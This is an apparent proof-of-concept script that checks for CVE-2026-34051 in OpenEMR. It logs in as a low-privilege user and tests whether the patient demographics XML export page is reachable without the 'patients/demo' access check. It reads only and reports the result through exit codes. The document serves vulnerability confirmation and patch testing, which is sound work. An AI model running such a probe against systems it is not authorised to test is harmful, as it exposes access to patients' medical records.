#!/usr/bin/env python3
"""
CVE-2026-34051 — OpenEMR Import/Export popup missing ACL (custom/export_xml.php).
Read/confirm-only. Patch commit 81c097f adds aclCheckCore('patients','demo').

Confirm: a low-privilege role (Front Office) reaches the Export Patient Demographics XML
endpoint, which the 8.0.0.3 patch gates behind the 'patients'/'demo' ACL. On the unpatched
build the export page is served; on the patched build an access-denied template is returned.
No data is written; the export page is only read.

Interface matches run_poc.py. Exit 0 = reachable (bypass), 2 = denied/not confirmed, 3 = env.
"""
import argparse, sys
import requests
requests.packages.urllib3.disable_warnings()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", default="")
    a = ap.parse_args()
    base = a.target.rstrip("/")
    s = requests.Session()

    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={a.site}",
               data={"new_login_session_management": "1", "authProvider": "Default",
                     "authUser": a.user, "clearPass": a.password, "languageChoice": "1"},
               allow_redirects=False, timeout=30, verify=False)
    loc = r.headers.get("Location", "")
    if not (r.status_code in (302, 303) and "token_main" in loc):
        print("[-] Authentication failed", file=sys.stderr)
        sys.exit(2)
    print(f"[+] Authenticated as low-priv user {a.user}")

    try:
        resp = s.get(f"{base}/custom/export_xml.php", params={"site": a.site},
                     timeout=30, verify=False)
    except requests.RequestException as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(3)
    body = resp.text or ""
    print(f"[*] export_xml.php -> HTTP {resp.status_code}, len={len(body)}")

    denied = any(m.lower() in body.lower() for m in
                 ["access denied", "aclcheckcore", "not authorized", "login_screen.php"])
    reachable = ("Export Patient Demographics XML" in body) or ('name="export_data"' in body)
    if reachable and not denied:
        print("[+] CONFIRMED: low-priv role reached the Import/Export demographics endpoint "
              "(missing ACL — patch 8.0.0.3 gates this behind patients/demo).")
        sys.exit(0)
    if denied:
        print("[-] Access denied (patched behavior).")
        sys.exit(2)
    print("[-] Not confirmed.")
    sys.exit(2)


if __name__ == "__main__":
    main()
